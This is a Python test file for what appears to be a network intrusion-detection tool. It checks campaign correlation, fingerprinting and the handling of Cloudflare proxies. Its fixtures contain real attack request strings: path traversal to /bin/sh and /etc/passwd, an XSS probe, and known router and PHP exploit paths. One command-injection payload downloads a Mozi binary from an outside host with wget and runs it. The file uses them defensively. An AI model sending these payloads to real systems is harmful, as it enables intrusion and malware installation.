"""Live decoy, 23 Dec 2026: five scanners loading "/?v=1" made "GET /" a campaign; a later visitor loading the home
page scored 92 (would-block) with nothing hostile in the request."""
import json
import time

from port_authority.config import CampaignConfig, FingerprintConfig
from port_authority.correlate import CampaignTracker, is_trivial_shape, payload_shape
from port_authority.engine.pipeline import Observation
from port_authority.fingerprint import Fingerprinter

WEAK = ["model p=0.54", "User-Agent claims a browser but sends no Accept-Language/Accept-Encoding",
        "fingerprint pah1_ge11_n01_---_a510e5066512"]
UA = "user-agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"


def feed(tracker, excerpt, reasons, score=60, n=6):
    for i in range(n):
        tracker.on_event({"src_ip": f"198.51.100.{i}", "score": score, "direction": "in", "ts": time.time() + i,
                          "excerpt": excerpt, "reasons": reasons})


def test_weak_signals_on_a_page_load_do_not_make_a_campaign(tmp_path):
    t = CampaignTracker(CampaignConfig(), str(tmp_path))
    feed(t, f"GET /?v=1 HTTP/1.1\n{UA}", WEAK)
    feed(t, f"GET /favicon.ico HTTP/1.1\n{UA}", ["honeypot: decoy hit"])  # a bare page load never is one
    feed(t, f"GET /admin/config.php HTTP/1.1\n{UA}", WEAK)  # weak signals alone never are
    assert t.list() == []
    assert t.score("", "GET / HTTP/1.1\n" + UA, 443) == (0, [])


def test_real_payload_campaign_still_forms_and_blocks(tmp_path):
    t = CampaignTracker(CampaignConfig(), str(tmp_path))
    payload = "GET /cgi-bin/.%2e/.%2e/.%2e/bin/sh HTTP/1.1"
    feed(t, payload, ["rule PA-8001 path traversal (70)"], score=70)
    assert len(t.list()) == 1
    score, reasons = t.score("", payload, 443)
    assert score == 92 and "campaign C-1" in reasons[0]


def test_saved_trivial_campaign_is_dropped_on_load(tmp_path):
    shape = payload_shape("GET /?v=1 HTTP/1.1")
    assert shape and is_trivial_shape(shape)
    (tmp_path / "campaigns.json").write_text(json.dumps({"active": {"abc": {
        "id": "C-1", "shape_id": "abc", "shape": shape, "first_ts": 1, "last_ts": time.time(), "sources": 5,
        "sample_sources": [], "max_score": 60, "hits": 5}}, "next": 2}))
    assert CampaignTracker(CampaignConfig(), str(tmp_path)).list() == []
    assert json.loads((tmp_path / "campaigns.json").read_text())["active"] == {}  # and removed from disk


def test_attack_shapes_are_not_trivial():
    for req in ("GET /index.php?s=/index/think\\app/invokefunction HTTP/1.1",
                "GET /../../etc/passwd HTTP/1.1", "POST /GponForm/diag_Form?images/ HTTP/1.1",
                "GET /?q=<script>alert(1)</script> HTTP/1.1", "GET /.env HTTP/1.1", "GET /wp-login.php HTTP/1.1",
                "GET /cgi-bin/.%2e/.%2e/bin/sh HTTP/1.1"):
        assert not is_trivial_shape(payload_shape(req)), req


def test_page_loads_are_trivial():
    for req in ("GET / HTTP/1.1", "GET /?v=1 HTTP/1.1", "GET /favicon.ico HTTP/1.1", "HEAD /robots.txt HTTP/1.0"):
        assert is_trivial_shape(payload_shape(req)), req


def obs(sensor, text):
    return Observation(sensor=sensor, src_ip="203.0.113.9", dst_port=443, proto="tcp", direction="in", text=text)


def test_weblog_line_is_not_judged_on_missing_headers():
    fp = Fingerprinter(lambda: FingerprintConfig())
    assert fp.observe(obs("weblog", f"GET / HTTP/1.1\n{UA}"), None) == (0, [])
    score, reasons = fp.observe(obs("weblog", "GET / HTTP/1.1\nuser-agent: Mozilla/5.0 HeadlessChrome/120.0"), None)
    assert score > 0 and "headless" in reasons[0]
    # a full packet still is (as a tie-breaker; it no longer scores on its own)
    o = obs("nfqueue", "GET / HTTP/1.1\r\nHost: x\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) "
                       "AppleWebKit/537.36 Chrome/120.0 Safari/537.36\r\n\r\n")
    fp.observe(o, None)
    assert o.tiebreak and "no Accept-Language" in o.tiebreak[1][0]


# Live decoy, 23 Dec 2026: example.org is proxied by Cloudflare to this server on port 80, so inline inspection
# sees Cloudflare edge addresses. Three edges relaying one visitor scored 92; in enforce mode they would have
# been banned, cutting off every Cloudflare visitor of every site on the server.
def _pipeline():
    from port_authority.config import Config
    from port_authority.engine.pipeline import Pipeline
    from port_authority.lists import ListManager
    cfg = Config()
    cfg.engine.custom_rules_dir = ""
    cfg.general.mode = "enforce"
    lists = ListManager()
    return Pipeline.build(cfg, lists, mode_getter=lambda: "enforce"), lists


ATTACK = (b"GET /cgi-bin/;cd${IFS}/tmp;wget${IFS}http://198.51.100.7/mozi.m;sh${IFS}mozi.m HTTP/1.1\r\n"
          b"Host: example.org\r\nCF-Connecting-IP: 203.0.113.50\r\nX-Forwarded-For: 203.0.113.50\r\n"
          b"User-Agent: Hello\r\n\r\n")


def pkt(src, payload, flags=0x18):
    return Observation(sensor="nfqueue", src_ip=src, dst_ip="192.0.2.1", src_port=40000, dst_port=80, proto="tcp",
                       payload=payload, tcp_flags=flags)


def test_attack_through_cloudflare_edge_is_dropped_but_edge_not_banned():
    pipeline, lists = _pipeline()
    d = pipeline.evaluate(pkt("172.69.7.106", ATTACK))
    assert d.would_block and not d.banned
    assert any("shared proxy (cloudflare) relaying visitor 203.0.113.50" in r for r in d.reasons), d.reasons
    assert not lists.is_banned("172.69.7.106")


def test_same_attack_direct_is_still_banned():
    pipeline, lists = _pipeline()
    d = pipeline.evaluate(pkt("198.51.100.66", ATTACK))
    assert d.would_block and not any("shared proxy" in r for r in d.reasons)
    assert d.banned and lists.is_banned("198.51.100.66")


def test_dos_guard_exempts_cloudflare_edges():
    from port_authority.config import Config
    from port_authority.dos import make_plan
    cfg = Config()
    cfg.dos.mode = "block"
    plan = make_plan(cfg, "enforce")
    assert "172.64.0.0/13" in plan.exempt and "104.16.0.0/13" in plan.exempt


# Live decoy, 26 Dec 2026: a Cloudflare edge was flagged (below the blocking score) for one visitor's request and
# the record named only the edge, so the visitor could not be looked up or reviewed.
def test_flagged_request_through_cloudflare_names_the_visitor():
    pipeline, lists = _pipeline()
    seen = []
    pipeline.geo_lookup = lambda ip: seen.append(ip) or "us"
    req = (b"GET / HTTP/1.1\r\nHost: example.org\r\nCF-Connecting-IP: 203.0.113.51\r\n"
           b"User-Agent: zgrab/0.x\r\n\r\n")
    d = pipeline.evaluate(pkt("172.70.94.83", req))
    assert d.score and not d.would_block, d
    assert "via shared proxy (cloudflare) for visitor 203.0.113.51" in d.reasons, d.reasons
    assert seen == ["203.0.113.51"]
    assert not lists.is_banned("172.70.94.83")


def test_direct_flagged_request_has_no_proxy_note():
    pipeline, _ = _pipeline()
    req = (b"GET / HTTP/1.1\r\nHost: example.org\r\nCF-Connecting-IP: 203.0.113.51\r\n"
           b"User-Agent: zgrab/0.x\r\n\r\n")
    d = pipeline.evaluate(pkt("198.51.100.67", req))
    assert not any("shared proxy" in r for r in d.reasons), d.reasons
